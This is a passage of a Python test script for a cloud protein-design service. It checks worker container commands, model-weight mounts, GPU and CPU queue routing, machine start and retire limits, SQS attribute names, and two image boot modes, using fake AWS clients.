          and "MPNNInferenceEngine" in text for text in (_dockerfile, _core_text)))
check("and neither installs anything for it, because it needs nothing the package lacks",
      "setup --only ligandmpnn" not in _dockerfile + _core_text
      and "ligandmpnn" not in " ".join(
          line for line in (_dockerfile + _core_text).splitlines()
          if "pip install" in line.lower()))
check("the build can be told to leave it out, from the one command anybody runs",
      "rfd3)     off=WITH_RFD3" in (ROOT / "deploy/aws/worker/build.sh").read_text()
      and "WITH_RFD3" in (ROOT / "deploy/aws/cdk/proteincad_stack.py").read_text())

check("the image builds Proteina its own environment",
      "setup --only proteina" in _dockerfile)
check("with an interpreter of its own, because upstream wants Python 3.12",
      "uv" in _dockerfile and "UV_PYTHON_INSTALL_DIR" in _dockerfile)
# uv's default install directory is under $HOME, which is /root and mode 700.
# The venv's bin/python is a symlink into it, so the default puts the
# interpreter in the image and out of reach of the uid that runs jobs.
check("kept somewhere the unprivileged container user can read",
      "/opt/uv-python" in _dockerfile and "a+rX" in _dockerfile)
check("and the build fails rather than ship a CPU-only torch",
      "CPU-only torch" in _dockerfile and "torch.version.cuda" in _dockerfile)
# The build that actually failed. cpdb-protein 0.2.0 has no cp312 wheel, so it
# compiles -- and this base image carries no compiler, which surfaced as
# `No such file or directory: 'cc'` blamed on a transitive dependency.
check("a compiler is installed, because one dependency has no cp312 wheel",
      "build-essential" in _dockerfile and "cpdb-protein" in _dockerfile)
check("inside the guard, so a build without the engine is unchanged",
      _dockerfile.index("build-essential")
      > _dockerfile.index("ARG WITH_PROTEINA"))
check("and setup says so itself rather than letting pip find out",
      "no C compiler here" in inspect.getsource(cw.setup_proteina)
      and "build-essential" in inspect.getsource(cw.setup_proteina))
# The step that refuses to ship the image points at the step that explains why,
# because the import error on its own names only the missing module.
check("the failing build says where the reason is",
      "proteina setup finished with 1" in _dockerfile
      and "WITH_PROTEINA=0" in _dockerfile)
check("the config tree every job copies is checked into the image",
      "targets_dict.yaml" in _dockerfile)
check("the engine can be left out of a build that does not want 6 GB of it",
      "WITH_PROTEINA" in _dockerfile)
check("and the interpreter the worker is told about is the one built",
      "PROTEINCAD_PROTEINA_PYTHON=/opt/proteina/.venv/bin/python" in _dockerfile
      and cw.PROTEINA_PYTHON == "/opt/proteina/.venv/bin/python")

with Box() as _box:
    _command = _box.worker.container_command("j1", Path("/opt/proteincad/work/j1"))
    _text = " ".join(_command)
    # The rule, not a second table: the worker mounts at /models/<model id> and
    # the engine joins its root to the id the protocol names. If those two ever
    # disagree the job fails with "complexa.ckpt is not in /models/..." about a
    # file that is mounted, which is the least diagnosable failure there is.
    for _name in cw.PROTEINA_WEIGHTS:
        check(f"{_name} is mounted where the engine derives its path",
              f":/models/{_name}:ro" in _text
              and str(cw.proteina_ckpt_dir(_name, "/models")) == f"/models/{_name}",
              f"/models/{_name}")
    check("and the container is told the parent of them, not one of them",
          "PROTEINCAD_PROTEINA_CKPTS=/models " in _text + " ", _text[-200:])
    # The all-atom engine, by the same rule: one checkpoint, mounted at
    # /models/<model id>, and the container told the directory rather than the
    # file -- because a mount is a directory and the engine accepts either.
    check("RFdiffusionAA's checkpoint is mounted where the engine looks",
          ":/models/rfdiffusion_aa:ro" in _text
          and "PROTEINCAD_RFAA_WEIGHTS=/models/rfdiffusion_aa" in _text,
          "/models/rfdiffusion_aa")
    check("RFdiffusion3's checkpoint is mounted where the engine looks, read-only",
          ":/models/rfdiffusion3:ro" in _text
          and "PROTEINCAD_RFD3_WEIGHTS=/models/rfdiffusion3" in _text)
    check("and it is run with the interpreter the image built for it",
          "PROTEINCAD_RFD3_PYTHON=/opt/rfd3/bin/python" in _text)
    check("and it is told the checkout and the interpreter the image built",
          "PROTEINCAD_RFAA_HOME=/opt/rf_diffusion_all_atom" in _text
          and "PROTEINCAD_RFAA_PYTHON=/opt/rfaa/bin/python" in _text,
          _text[-240:])
    # The two schedule caches. RFdiffusionAA keeps both inside its own
    # checkout, builds the paths from __file__ and exposes neither in its
    # config -- there is no `inference.schedule_directory_path` to pass as
    # there is for RFdiffusion -- so mounting over them is the only fix, and
    # the first hosted run died without it. Both are checked because they are
    # reached at different moments: one building the sampler, one per design.
    for _cache in cw.RFAA_CACHE_DIRS:
        check(f"RFdiffusionAA's {_cache} is mounted writable over the read-only checkout",
              f":/opt/rf_diffusion_all_atom/{_cache}:rw" in _text,
              f"/opt/rf_diffusion_all_atom/{_cache}")
    check("and the precomputed seed is where the engine will look for it",
          "PROTEINCAD_RFAA_CACHE_SEED=/opt/rfaa-schedule-cache" in _text,
          _text[-240:])
    check("with the interpreter the image built",
          "PROTEINCAD_PROTEINA_PYTHON=/opt/proteina/.venv/bin/python" in _text)
    # ensure_mount_dirs walks the catalogue, so the three arrived with it --
    # but docker creates a missing bind source as root, and this process is a
    # system account, so a directory it did not make is one it cannot download
    # into ever after.
    # Same hazard as the weights directories below, one level in: a bind
    # source inside the job's directory that the worker did not make is made
    # by the daemon as root, and then the container -- which runs as this
    # process's uid -- cannot write into the directory that exists to be
    # written into. EACCES instead of EROFS, which is the same job failing
    # with a less honest error than the one being fixed.
    #
    # The invariant rather than the instance: every mount source under the job
    # directory has to be in WORK_DIRS, so a mount added without a directory
    # is caught whichever engine adds it.
    _job_dir = Path("/opt/proteincad/work/j1")
    _mounted = [argument.split(":")[0]
                for flag, argument in zip(_command, _command[1:]) if flag == "-v"]
    _inside = sorted({Path(source).relative_to(_job_dir).parts[0]
                      for source in _mounted
                      if source.startswith(str(_job_dir) + "/")})
    check("every mount source inside the job directory is one the worker creates",
          _inside and set(_inside) <= set(sqs_worker.WORK_DIRS),
          ", ".join(sorted(set(_inside) - set(sqs_worker.WORK_DIRS)))
          or ", ".join(_inside))
    _box.worker.ensure_mount_dirs()
    check("every weights directory exists before docker can invent one as root",
          all(_box.worker.model_dir(name).is_dir() for name in cw.MODELS_BY_ID),
          ", ".join(n for n in cw.MODELS_BY_ID
                    if not _box.worker.model_dir(n).is_dir()) or "all present")


# =========================================================== the second fleet
#
# Stage three runs without a GPU, so there is a second shape of machine. What
# these check is not that it exists but that the two cannot be confused: work
# that needs a card never waits where a cardless machine would claim it, work
# that does not is never stranded, and neither machine's buttons reach the
# other's record.

section("a deployment with no CPU fleet is the deployment that was there before")
with World() as world:
    check("no cardless machine is offered", cloud_api.offered_cpus() == [])
    check("and the fleet is not ready, which is what every test of it asks",
          not cloud_api.fleet_ready(cloud_api.CPU_FLEET))
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told nothing about a second machine", "cpu" not in view,
          str(sorted(view))[:80])
    answer = world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a site score is accepted", answer["statusCode"] == 200, str(answer["json"])[:90])
    check("and still waits on the one queue there is",
          len(world.sqs.lane(cloud_api.queue_url())) == 1
          and world.sqs.queues.get("https://sqs.example/cpu") is None)
    check("asking for a cardless machine says how to have one, not 'no such type'",
          "cpuInstanceTypes" in world.call(
              "POST", "/machine/start", {"type": "c7i.2xlarge"})["json"]["error"],
          world.call("POST", "/machine/start",
                     {"type": "c7i.2xlarge"})["json"]["error"][:90])

section("which lane a job waits on")
with World(**CPU_FLEET) as world:
    world.call("POST", "/design", spec())
    check("a design waits where only machines with cards look",
          len(world.sqs.lane(cloud_api.queue_url())) == 1
          and not world.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET)))

with World(**CPU_FLEET) as world:
    answer = world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a site score is accepted", answer["statusCode"] == 200, str(answer["json"])[:90])
    check("and waits on the cardless lane, which both machines read",
          len(world.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET))) == 1
          and not world.sqs.lane(cloud_api.queue_url()))
    # Cheaper and quicker on a card, so that is what an unattended score
    # starts. The cardless machine is the fallback, not the first choice.
    check("with nothing running, it starts a card rather than a cardless box",
          len(world.ec2.launched) == 1
          and world.ec2.launched[0]["InstanceType"] == "g4dn.xlarge",
          str([one["InstanceType"] for one in world.ec2.launched]))

# A card that cannot be had at all is the case the second fleet exists for.
# The GPU quota and the Standard quota are different limits, so this is an
# account out of the first with plenty of the second -- which is the ordinary
# case, not a contrived one.
with World(over_quota=["g4dn.xlarge", "g6.xlarge"], **CPU_FLEET) as world:
    answer = world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a quota that refuses every card does not refuse the job",
          answer["statusCode"] == 200, str(answer["json"])[:90])
    check("the cardless machine is started instead",
          [one["InstanceType"] for one in world.ec2.launched] == ["c7i.2xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))
    check("and it is launched from the cardless template, not the card's",
          world.ec2.launched[0]["LaunchTemplate"]["LaunchTemplateId"] == "lt-0cpu456",
          str(world.ec2.launched[0]["LaunchTemplate"]))
    check("the card's record is left saying there is no card",
          world.record()["state"] in ("gone", "failed"), world.record().get("state"))
    check("and the cardless machine's record is the one that is coming up",
          world.record(cloud_api.CPU_FLEET)["state"] == "booting",
          world.record(cloud_api.CPU_FLEET).get("state"))

# A design, though, is never moved to a machine that could not run it.
with World(over_quota=["g4dn.xlarge", "g6.xlarge"], **CPU_FLEET) as world:
    world.call("POST", "/design", spec())
    check("a design whose card cannot start does not fall back to cores",
          world.ec2.launched == [], str(world.ec2.launched))

section("starting the machine with no card in it")
with World(**CPU_FLEET) as world:
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told there is one", isinstance(view.get("cpu"), dict))
    cpu = view["cpu"]
    check("with its own menu, priced per hour",
          [one["id"] for one in cpu["types"]] == ["c7i.2xlarge", "c7i.4xlarge"]
          and all(one["usd_per_hour"] > 0 and one["vcpus"] > 0 for one in cpu["types"]))
    check("the cheapest is the default, so nobody pays more by not choosing",
          cpu["default_type"] == "c7i.2xlarge")
    check("it has no model weights at all, because PLACER's are in the image",
          cpu["models"] == [])
    check("and it says plainly that no engine will run on it",
          sorted(cpu["cannot_run"]) == ["esm3", "prodit", "proteina", "rfdiffusion",
                                        "rfdiffusion3", "rfdiffusion_aa"]
          and "no GPU" in cpu["cannot_run"]["rfdiffusion"],
          str(sorted(cpu["cannot_run"])))

    answer = world.call("POST", "/machine/start", {"type": "c7i.4xlarge"})
    check("naming a cardless type starts a cardless machine",
          answer["statusCode"] == 200
          and [one["InstanceType"] for one in world.ec2.launched] == ["c7i.4xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))
    check("the type asked for is the type that was launched -- no promotion",
          world.record(cloud_api.CPU_FLEET)["instance_type"] == "c7i.4xlarge")
    check("the card's record was not touched",
          world.record().get("instance_type", "") == "",
          str(world.record())[:80])
    check("and the reply carries the machine that was started",
          answer["json"]["cpu"]["state"] == "booting",
          str(answer["json"]["cpu"].get("state")))

with World(**CPU_FLEET) as world:
    # Both at once is the point of two fleets: the card designs while the
    # cardless machine scores.
    world.machine_is("ready", instance_type="g4dn.xlarge")
    answer = world.call("POST", "/machine/start", {"type": "c7i.2xlarge"})
    check("a cardless machine starts even though a card is already running",
          answer["statusCode"] == 200 and len(world.ec2.launched) == 1,
          str(world.ec2.launched))
    check("and the card is still the card",
          world.record()["instance_type"] == "g4dn.xlarge")

with World(**CPU_FLEET) as world:
    world.machine_is("ready", of=cloud_api.CPU_FLEET, instance_type="c7i.2xlarge")
    answer = world.call("POST", "/machine/start", {"type": "c7i.4xlarge"})
    check("asking for a different size while one is up starts nothing",
          answer["statusCode"] == 200 and world.ec2.launched == [])
    check("and the answer is the machine that is actually there",
          answer["json"]["cpu"]["type"] == "c7i.2xlarge",
          str(answer["json"]["cpu"].get("type")))

with World(**CPU_FLEET) as world:
    for _ in range(int(ENVIRONMENT["PROTEINCAD_MACHINE_STARTS"])):
        world.machine_is("gone", of=cloud_api.CPU_FLEET, instance_id="")
        world.call("POST", "/machine/start", {"type": "c7i.2xlarge"})
    world.machine_is("gone", of=cloud_api.CPU_FLEET, instance_id="")
    refused = world.call("POST", "/machine/start", {"type": "c7i.2xlarge"})
    check("cardless starts run out at the same daily limit",
          refused["statusCode"] == 429, str(refused["statusCode"]))
    check("and the message names that machine rather than the card",
          "CPU machine" in refused["json"]["error"], refused["json"]["error"][:70])
    world.machine_is("gone", instance_id="")
    check("a day of scoring has not used up the right to start a card",
          world.call("POST", "/machine/start")["statusCode"] == 200)

section("retiring one machine, not the other")
with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_id="i-card")
    world.machine_is("ready", of=cloud_api.CPU_FLEET, instance_id="i-cores")
    answer = world.call("POST", "/machine/retire", {"machine": "cpu"})
    check("the cardless machine is asked to stand down",
          answer["statusCode"] == 200
          and world.record(cloud_api.CPU_FLEET)["retire_instance"] == "i-cores")
    check("and the card is not", not world.record().get("retire_instance"))
    check("a machine that is not one of the two is refused by name",
          world.call("POST", "/machine/retire",
                     {"machine": "tpu"})["statusCode"] == 400)

with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_id="i-card")
    answer = world.call("POST", "/machine/retire", {"machine": "cpu"})
    check("retiring a cardless machine that does not exist says which one it meant",
          answer["statusCode"] == 409 and "CPU machine" in answer["json"]["error"],
          answer["json"].get("error", "")[:70])

section("a machine that is up but not watching the lane")
# The transitional case, and the one that would have stranded jobs silently: a
# card created before this deployment had a second lane drains one queue for
# the rest of its life. The configuration says cards drain both; that machine
# does not, and it says so in `lanes`.
with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_type="g4dn.xlarge", lanes="")
    world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a card that drains only its own lane does not count as cover",
          [one["InstanceType"] for one in world.ec2.launched] == ["c7i.2xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))

with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_type="g4dn.xlarge", lanes="gpu,cpu")
    world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a card that does drain it needs no second machine",
          world.ec2.launched == [], str(world.ec2.launched))

# And the other way round, which costs money rather than time: a cardless
# machine that is up and watching the lane must not be joined by a card. A
# card is the fleet to *start* for a site score, because it is quicker and
# cheaper than starting cores -- but a machine already running and already
# reading that lane is cheaper than either, since it costs nothing more.
with World(**CPU_FLEET) as world:
    world.machine_is("ready", of=cloud_api.CPU_FLEET, instance_type="c7i.2xlarge")
    world.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    check("a cardless machine that is up and reading the lane is not joined by a card",
          world.ec2.launched == [],
          str([one["InstanceType"] for one in world.ec2.launched]))

# A design, though, needs the card whatever else is running.
with World(**CPU_FLEET) as world:
    world.machine_is("ready", of=cloud_api.CPU_FLEET, instance_type="c7i.2xlarge")
    world.call("POST", "/design", spec())
    check("and a design still starts one, because cores cannot run it",
          [one["InstanceType"] for one in world.ec2.launched] == ["g4dn.xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))

section("the waker, per lane")
with World(**CPU_FLEET) as world:
    world.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET)).append(
        {"Body": "{}", "ReceiptHandle": "r0"})
    report = cloud_api.waker({})
    check("work waiting on the cardless lane with nothing up starts a machine",
          [one["InstanceType"] for one in world.ec2.launched] == ["c7i.2xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))
    check("and the report says which fleet it was",
          report["fleets"]["cpu"]["launched"] is True
          and report["fleets"]["gpu"]["launched"] is False,
          str(report["fleets"]))

with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_type="g4dn.xlarge", lanes="gpu,cpu")
    world.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET)).append(
        {"Body": "{}", "ReceiptHandle": "r0"})
    cloud_api.waker({})
    check("a card that is up and draining that lane is enough",
          world.ec2.launched == [], str(world.ec2.launched))

with World(**CPU_FLEET) as world:
    world.machine_is("ready", instance_type="g4dn.xlarge", lanes="")
    world.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET)).append(
        {"Body": "{}", "ReceiptHandle": "r0"})
    cloud_api.waker({})
    check("a card that is not draining it is not enough",
          [one["InstanceType"] for one in world.ec2.launched] == ["c7i.2xlarge"],
          str([one["InstanceType"] for one in world.ec2.launched]))

section("the names SQS actually has")
#
# `ApproximateNumberOfMessagesVisible` is not one of them. It reads like one --
# `...NotVisible` and `...Delayed` exist, so the set looks symmetrical -- but
# the depth of a queue is plain `ApproximateNumberOfMessages`, and SQS answers
# anything else with
#
#     InvalidAttributeName: Unknown Attribute ApproximateNumberOfMessagesVisible
#
# rejecting the whole call, including valid names requested alongside it. Both
# callers asked for the invented one until 2026-11-28, and both handle an
# unreadable queue by carrying on quietly: the waker logged and reported
# nothing waiting, so it never started a machine for a queued job in its life,
# and the worker logged and stayed up, so no machine ever turned itself off.
# Every check here passed throughout, because `tools/fake_aws.py` answered to
# the invented name too. It now refuses it, which is what gives the idle and
# waker tests above their teeth -- they fail outright if either caller drifts
# back to a name the service does not have.
_asked = set()
for _source in (inspect.getsource(cloud_api.wake_one),
                inspect.getsource(sqs_worker.Worker.queue_depth)):
    _asked |= set(re.findall(r'"(Approximate[A-Za-z]+)"', _source))
check("every queue attribute either caller asks for is one SQS has",
      _asked and _asked <= set(FakeSqs.QUEUE_ATTRIBUTES),
      ", ".join(sorted(_asked)) or "none found")
check("and the depth is read from the one that means depth",
      "ApproximateNumberOfMessages" in _asked)
check("the invented name is gone from both of them",
      "ApproximateNumberOfMessagesVisible" not in _asked)
try:
    FakeSqs().get_queue_attributes(QueueUrl="https://sqs.example/queue",
                                   AttributeNames=["ApproximateNumberOfMessagesVisible"])
    _said = "it answered"
except Exception as _error:
    _said = str(_error)
check("the fake refuses an invented name the way the service does",
      "InvalidAttributeName" in _said and "Unknown Attribute" in _said,
      _said[:72])

section("the worker on a machine with no card")
with Box(fleet=cloud_api.CPU_FLEET, **CPU_FLEET) as box:
    check("it knows which machine it is", box.worker.fleet == "cpu"
          and box.worker.cards is False)
    check("and drains one lane: the cardless one",
          box.worker.queues == ["https://sqs.example/cpu"], str(box.worker.queues))
    command = box.worker.container_command("j1", Path(box.temp) / "work")
    check("the container is not handed a card it has not got",
          "--gpus" not in command,
          "docker refuses the run outright: could not select device driver nvidia")
    check("everything else about the container is unchanged",
          "--network" in command and "none" in command and "--read-only" in command)

    box.worker.announce(cloud_api.READY, lanes=",".join(box.worker.lanes))
    check("it writes its state under its own record, not the card's",
          box.record(cloud_api.CPU_FLEET)["state"] == "ready"
          and not box.record().get("state"),
          str(box.record())[:60])
    check("and says which lanes it drains, so the API need not assume",
          box.record(cloud_api.CPU_FLEET)["lanes"] == "cpu")

# A job needing a card, picked up by a machine with none. Unreachable by the
# lanes above -- which is why it is checked: the reachable version of this
# failure is a container dying on the nvidia runtime, naming a device driver.
with Box(fleet=cloud_api.CPU_FLEET, **CPU_FLEET) as box:
    job_id = box.enqueue()
    message = box.sqs.lane(cloud_api.queue_url(cloud_api.CPU_FLEET))
    message.append({"Body": json.dumps({"job_id": job_id}), "ReceiptHandle": "r0"})
    box.worker.run(rounds=1)
    job = box.job(job_id)
    check("it is failed rather than run", job["status"] == "failed"
          and box.container_calls == [])
    check("the reason says the job needs a GPU and this machine has none",
          "needs a GPU" in job["error"] and "CPU lane" in job["error"],
          job["error"][:90])
    check("and says what to do about it, which is submit it again",
          "Submit it again" in job["error"])

section("the worker on a card, which drains both lanes")
with Box(**CPU_FLEET) as box:
    check("its own lane first, so design work is preferred",
          box.worker.queues == ["https://sqs.example/queue", "https://sqs.example/cpu"],
          str(box.worker.queues))
    check("and it says so where the API can read it",
          box.worker.lanes == ["gpu", "cpu"], str(box.worker.lanes))

    box.sqs.lane("https://sqs.example/cpu").append(
        {"Body": "{}", "ReceiptHandle": "rc0"})
    check("work on the cardless lane counts towards staying up",
          box.worker.queue_depth() == 1, str(box.worker.queue_depth()))
    box.worker.last_worked = box.clock - 40 * 60
    box.worker.run(rounds=1)
    check("so it does not shut down with a site score waiting",
          box.powered_off == [], str(box.powered_off))

with Box(**CPU_FLEET) as box:
    # Taken off the other lane, and deleted against the other lane. A receipt
    # handle is only valid against the queue that issued it: deleting against
    # the wrong one does nothing at all, quietly, and the job comes back when
    # the visibility timeout lapses.
    answer = box.call("POST", "/placer", {
        "pdb": Path("tools/fixtures/1ubq.pdb").read_text(),
        "site": {"targetRes": "A-45"}}, function="submit")
    job_id = answer["json"]["id"]
    check("the score is waiting on the cardless lane",
          len(box.sqs.lane("https://sqs.example/cpu")) == 1, str(answer["json"])[:80])
    message = box.worker.receive()
    check("the card picks it up from there", message is not None
          and json.loads(message["Body"])["job_id"] == job_id)
    check("and remembers which lane it came from, so the delete lands",
          message["proteincad:queue"] == "https://sqs.example/cpu",
          str(message.get("proteincad:queue")))
    box.worker.delete(message)
    check("the message is gone from that lane, not from the card's",
          box.sqs.deleted == [message["ReceiptHandle"]], str(box.sqs.deleted))


# ------------------------------------------------------------ two ways to boot
#
# One image with everything in it, or a small one at boot and that one on
# demand. What has to hold above all is that the first is exactly what it was:
# it is what `deploy/aws/boot-mode.sh classic` goes back to.
section("two ways to boot, and the old one is untouched")

CORE = "123.dkr.ecr.us-east-1.amazonaws.com/proteincad-core@sha256:" + "c" * 64
CONTROL = tempfile.mkdtemp(prefix="proteincad-ctl-")


class Docker:
    """Stand in for the docker command line: which images are here, and a pull."""

    def __init__(self, have=(), fails=""):
        self.have, self.fails, self.calls = set(have), fails, []

    def __call__(self, arguments, given=None):
        self.calls.append((list(arguments), given))
        rest = arguments[2:] if arguments[:1] == ["--config"] else arguments
        if rest[:2] == ["image", "inspect"]:
            return {"code": 0 if rest[2] in self.have else 1, "tail": ""}
        if rest[0] == self.fails:
            return {"code": 1, "tail": "no space left on device"}
        if rest[0] == "pull":
            self.have.add(rest[-1])
        return {"code": 0, "tail": ""}

    def pulled(self):
        return [a[-1] for a, _ in self.calls if "pull" in a]


class FakeEcr:
    def get_authorization_token(self):
        import base64
        return {"authorizationData": [
            {"authorizationToken": base64.b64encode(b"AWS:a-token").decode()}]}


def split_box(docker, **more):
    box = Box(PROTEINCAD_BOOT_MODE="split", PROTEINCAD_IMAGE_CORE=CORE,
              PROTEINCAD_CONTROL=CONTROL, **more)
    box.worker._docker_cli = docker
    cloud_api.set_client("ecr", FakeEcr())
    return box


def run_spec(box, body):
    """One job, whatever its spec, through the whole of the worker."""
    job_id = box.enqueue()
    box.s3.objects[("proteincad-data", box.job(job_id)["spec_key"])] = json.dumps(body).encode()
    box.worker.handle(box.worker.receive())
    return box.job(job_id)


FOLD = {"version": 1, "kind": "fold", "complex": {"pdb": BACKBONE, "binderChains": ["A"]},
        "target": {}, "run": {"numDesigns": 1}}
PREDICT = {"version": 1, "kind": "predict", "chains": [
    {"id": "A", "type": "protein", "sequence": "ACDEFGHIKL"}], "run": {}}
RFD3 = {"version": 1, "kind": "binder", "engine": "rfdiffusion3", "mode": "monomer",
        "run": {"numDesigns": 1}}


def image_of(command):
    return command[-2]


# The command itself, against what it was before any of this: rendered by the
# snapshot's own code, so a change to a mount or a flag fails here by name.
import subprocess as _subprocess                                     # noqa: E402

_old = _subprocess.run(["git", "show", "refs/backup/before-boot-split:proteincad/sqs_worker.py"],
                       cwd=ROOT, capture_output=True, text=True)
if _old.returncode == 0:
    _namespace = {"__name__": "proteincad._old_worker", "__package__": "proteincad"}
    exec(compile(_old.stdout, "old_sqs_worker.py", "exec"), _namespace)
    with Box() as box:
        _was = _namespace["Worker"].container_command(box.worker, "j1", Path("/w/j1"))
        check("the classic container command is the one it always was",
              box.worker.container_command("j1", Path("/w/j1")) == _was, f"{len(_was)} arguments")
else:
    print("  ·    no snapshot ref here to compare the classic command with")

with Box() as box:
    docker = Docker()
    box.worker._docker_cli = docker
    check("a machine told nothing boots the classic way",
          box.worker.boot_mode == "classic" and not box.worker.split)
    done = run_spec(box, FOLD)
    check("where a fold is checked by ESMFold, as it always was",
          done["status"] == "done" and any("esmfold" in d for d in box.downloads)
          and not any("boltz1" in d for d in box.downloads), done["error"])
    check("in the classic image, and no other is asked about",
          image_of(box.container_calls[-1]) == box.worker.image and docker.calls == [])
    done = run_spec(box, PREDICT)
    check("and a prediction is refused by name rather than failing in the container",
          done["status"] == "failed" and "boot-mode.sh split" in done["error"],
          done["error"][:80])
    check("before anything was downloaded or run for it", len(box.container_calls) == 1)

for mode, core, why in (("split", "", "split with no core image"),
                        ("sideways", CORE, "a mode nobody has heard of")):
    with Box(PROTEINCAD_BOOT_MODE=mode, PROTEINCAD_IMAGE_CORE=core) as box:
        check(f"{why} is the classic way", not box.worker.split)

with split_box(Docker(have={CORE})) as box:
    run_spec(box, RFD3)
    check("in split mode RFdiffusion3 runs in the core image",
          image_of(box.container_calls[-1]) == CORE, image_of(box.container_calls[-1])[-20:])
    run_spec(box, FOLD)
    check("a fold nobody specified is checked by Boltz-1 there",
          image_of(box.container_calls[-1]) == CORE
          and any("boltz1" in d for d in box.downloads)
          and not any("esmfold" in d for d in box.downloads))
    run_spec(box, PREDICT)
    check("and a prediction runs there too", image_of(box.container_calls[-1]) == CORE)
    check("the classic image was never fetched for any of them",
          box.worker._docker_cli.pulled() == [])

with split_box(Docker(have={CORE})) as box:
    written = {}
    box.worker._run_container = lambda command, job_id, timeout: (
        written.update(json.loads((Path(command[command.index("-v") + 1].split(":")[0])
                                   / "spec.json").read_text())),
        box.plain_success(command, job_id, timeout))[1]
    run_spec(box, FOLD)
    check("the container is told which check to run, not left to guess",
          (written.get("run") or {}).get("folder") == "boltz1", str(written.get("run")))
    run_spec(box, {**FOLD, "score": {"mode": "pocket", "site": {"targetRes": "A-3"}}})
    check("a fold that also scores sites keeps ESMFold, because PLACER is beside it",
          (written.get("run") or {}).get("folder") == "esmfold"
          and image_of(box.container_calls[-1]) == box.worker.image)

with split_box(Docker(have={CORE})) as box:
    docker = box.worker._docker_cli
    done = run_spec(box, spec())
    check("an engine core has not got fetches the classic image, once",
          done["status"] == "done" and docker.pulled() == [box.worker.image], done["error"])
    check("signed in with a password on standard input, not in the command",
          any("login" in a and given == "a-token" for a, given in docker.calls)
          and not any("a-token" in " ".join(a) for a, _ in docker.calls))
    check("into a config it may write, under a unit with no home",
          all(a[1].startswith(CONTROL) for a, _ in docker.calls if a[0] == "--config"))
    run_spec(box, spec())
    check("and the second such job does not fetch it again", len(docker.pulled()) == 1)

with split_box(Docker(have={CORE}, fails="pull")) as box:
    done = run_spec(box, spec())
    check("an image that will not come fails the job with docker's reason and the way back",
          done["status"] == "failed" and "no space left" in done["error"]
          and "boot-mode.sh classic" in done["error"] and not box.container_calls,
          done["error"][:70])

with split_box(Docker(have={CORE})) as box:
    for name in ("boltz1",):
        manifest = json.loads(box.s3.objects[("proteincad-data", "weights/manifest.json")])
        manifest["models"].pop(name)
        box.s3.objects[("proteincad-data", "weights/manifest.json")] = \
            json.dumps(manifest).encode()
    done = run_spec(box, FOLD)
    check("with no Boltz-1 weights published a fold still runs, the old way",
          done["status"] == "done" and any("esmfold" in d for d in box.downloads),
          done["error"])

with split_box(Docker(have={CORE})) as box:
    classic = box.worker.container_command("j1", Path("/w/j1"))
    core = box.worker.core_command("j1", Path("/w/j1"))
    text = " ".join(core)
    for flag in ("--network none", "--read-only", "--cap-drop ALL",
                 "--security-opt no-new-privileges", "--memory 12g", "--memory-swap 12g",
                 "--pids-limit 512", "--gpus all", "--user", "HOME=/work/home",
                 "TMPDIR=/work/tmp", "HF_HUB_OFFLINE=1"):
        check(f"the core container is held by {flag} as well",
              flag in text and flag in " ".join(classic))
    writable = [core[i + 1] for i, a in enumerate(core) if a == "-v" and core[i + 1].endswith("rw")]
    check("and may write to its own job and nowhere else", writable == ["/w/j1:/work:rw"],
          str(writable))
    environment = dict(core[i + 1].split("=", 1) for i, a in enumerate(core) if a == "-e")
    _core_file = (ROOT / "deploy" / "aws" / "worker" / "Dockerfile.core").read_text()
    for name in ("PROTEINCAD_RFD3_PYTHON", "PROTEINCAD_RFD3_WEIGHTS",
                 "PROTEINCAD_BOLTZ_PYTHON", "PROTEINCAD_BOLTZ_WEIGHTS"):
        check(f"the host and the core image agree on {name}",
              f"{name}={environment[name]}" in _core_file, environment[name])
    for path in (environment["PROTEINCAD_RFD3_WEIGHTS"], environment["PROTEINCAD_BOLTZ_WEIGHTS"]):
        check(f"{path} is mounted read-only", f":{path}:ro" in text)

with split_box(Docker(have={CORE}), PROTEINCAD_BOOT_TIMES="start=40,image=150") as box:
    box.worker.run(rounds=1)
    record = box.machine_record()
    check("a machine says how it booted and where the time went",
          record.get("boot_mode") == "split" and record.get("boot_times") == "start=40,image=150")
    check("and claims no engine list, because the rest is one download away",
          not record.get("image_engines"))
with Box() as box:
    box.worker.run(rounds=1)
    check("a classic machine still says what its image holds",
          "rfdiffusion" in str(box.machine_record().get("image_engines"))
          and box.machine_record().get("boot_mode") == "classic")

section("the core image, as its file says")
check("one torch, in the system interpreter, under both environments",
      _core_file.count("pip install torch==") == 1
      and _core_file.count("--system-site-packages") >= 2
      and f"torch=={cw.RFD3_TORCH}+{cw.RFD3_CUDA}" in _core_file)
check("and a second copy of it fails the build",
      _core_file.count("a second torch at") == 2)
check("Boltz-1's entry point is imported and its options asked for by name",
      "from boltz.main import predict" in _core_file)
_asked = {a for a in cw.BoltzModel(python="p", weights="/w").command(
    Path("/i"), Path("/o"), {"potentials": True}, 1) if a.startswith("--")}
check("every option a run passes is one the build checks for",
